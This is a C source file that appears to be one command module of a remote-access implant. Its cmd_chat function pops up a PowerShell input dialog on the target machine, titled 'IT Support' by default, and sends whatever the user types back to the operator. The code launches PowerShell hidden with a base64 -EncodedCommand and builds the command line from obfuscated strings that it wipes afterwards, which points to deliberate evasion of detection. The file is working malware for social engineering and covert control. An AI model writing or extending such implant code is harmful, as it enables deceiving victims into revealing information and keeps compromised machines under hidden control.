#include "zerin.h"
#include "obf_strings_gen.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>

/* ── cmd_chat ────────────────────────────────────────────────────────
 * Display a dialog on the target showing the operator's message,
 * with an input field for the user to type a response.
 *
 * args[0]: operator's message
 * args[1] (optional): dialog title (default "IT Support")
 *
 * Returns the user's typed response as output, or empty if cancelled.
 * ─────────────────────────────────────────────────────────────────── */
int cmd_chat(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    const char *message = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "";
    const char *title   = (task->num_args >= 2 && task->args[1]) ? task->args[1] : "IT Support";

    /*
     * Use PowerShell + Microsoft.VisualBasic.InputBox to show a dialog
     * that has a text input field. The user can type a response.
     *
     * We escape single quotes by doubling them for PS string safety.
     */

    /* Escape single quotes in message and title */
    size_t msg_len = strlen(message);
    size_t ttl_len = strlen(title);
    char *esc_msg = (char *)malloc(msg_len * 2 + 1);
    char *esc_ttl = (char *)malloc(ttl_len * 2 + 1);
    if (!esc_msg || !esc_ttl) {
        free(esc_msg);
        free(esc_ttl);
        result->error_code = -1;
        result->error_message = _strdup("Out of memory");
        return -1;
    }

    size_t j = 0;
    for (size_t i = 0; i < msg_len; i++) {
        if (message[i] == '\'') { esc_msg[j++] = '\''; esc_msg[j++] = '\''; }
        else esc_msg[j++] = message[i];
    }
    esc_msg[j] = '\0';

    j = 0;
    for (size_t i = 0; i < ttl_len; i++) {
        if (title[i] == '\'') { esc_ttl[j++] = '\''; esc_ttl[j++] = '\''; }
        else esc_ttl[j++] = title[i];
    }
    esc_ttl[j] = '\0';

    /* Build the PowerShell script string (single-quote escaped, no shell issues) */
    char ps_script[4096];
    snprintf(ps_script, sizeof(ps_script),
        "Add-Type -AssemblyName Microsoft.VisualBasic; "
        "$r = [Microsoft.VisualBasic.Interaction]::InputBox('%s', '%s', ''); "
        "Write-Output $r",
        esc_msg, esc_ttl);

    free(esc_msg);
    free(esc_ttl);

    /* Convert to UTF-16LE and base64 for -EncodedCommand to avoid
     * double-quote injection in the command line. */
    extern char *base64_encode(const uint8_t *data, size_t len, size_t *out_len);
    int wlen = MultiByteToWideChar(CP_UTF8, 0, ps_script, -1, NULL, 0);
    if (wlen <= 0) {
        result->success = false;
        result->error_code = -1;
        result->error_message = _strdup("Failed to convert script to wide string");
        return -1;
    }
    wchar_t *wscript = (wchar_t *)malloc((size_t)wlen * sizeof(wchar_t));
    if (!wscript) {
        result->error_code = -1;
        result->error_message = _strdup("Out of memory");
        return -1;
    }
    MultiByteToWideChar(CP_UTF8, 0, ps_script, -1, wscript, wlen);

    /* base64 encode the UTF-16LE bytes (exclude null terminator) */
    size_t b64_len = 0;
    char *b64 = base64_encode((const uint8_t *)wscript,
                               (size_t)(wlen - 1) * sizeof(wchar_t), &b64_len);
    free(wscript);
    if (!b64) {
        result->error_code = -1;
        result->error_message = _strdup("Base64 encoding failed");
        return -1;
    }

    char ps_fmt[128];
    obf_decrypt_to(OBF_PS_ENCODED, ps_fmt, sizeof(ps_fmt));
    char script[8192];
    snprintf(script, sizeof(script), ps_fmt, b64);
    obf_wipe(ps_fmt, sizeof(ps_fmt));
    free(b64);

    /* Execute and capture output */
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE stdout_rd = NULL, stdout_wr = NULL;

    if (!CreatePipe(&stdout_rd, &stdout_wr, &sa, 0)) {
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("Failed to create pipe");
        return -1;
    }
    SetHandleInformation(stdout_rd, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    si.cb         = sizeof(si);
    si.dwFlags    = STARTF_USESTDHANDLES;
    si.hStdOutput = stdout_wr;
    si.hStdError  = stdout_wr;
    si.hStdInput  = NULL;

    BOOL ok = CreateProcessA(NULL, script, NULL, NULL, TRUE,
                             CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    CloseHandle(stdout_wr);

    if (!ok) {
        CloseHandle(stdout_rd);
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("Failed to launch dialog");
        return -1;
    }

    /* Wait up to 5 minutes for user response */
    WaitForSingleObject(pi.hProcess, 300000);

    /* Read response */
    char buf[4096];
    DWORD bytes_read = 0;
    size_t total = 0;

    while (ReadFile(stdout_rd, buf + total,
                    (DWORD)(sizeof(buf) - total - 1), &bytes_read, NULL) && bytes_read > 0) {
        total += bytes_read;
        if (total >= sizeof(buf) - 1) break;
    }
    buf[total] = '\0';
    CloseHandle(stdout_rd);

    /* Trim trailing whitespace (newlines from PowerShell) */
    while (total > 0 && (buf[total - 1] == '\n' || buf[total - 1] == '\r' || buf[total - 1] == ' ')) {
        buf[--total] = '\0';
    }

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    result->success = true;
    result->output  = _strdup(buf);
    return 0;
}
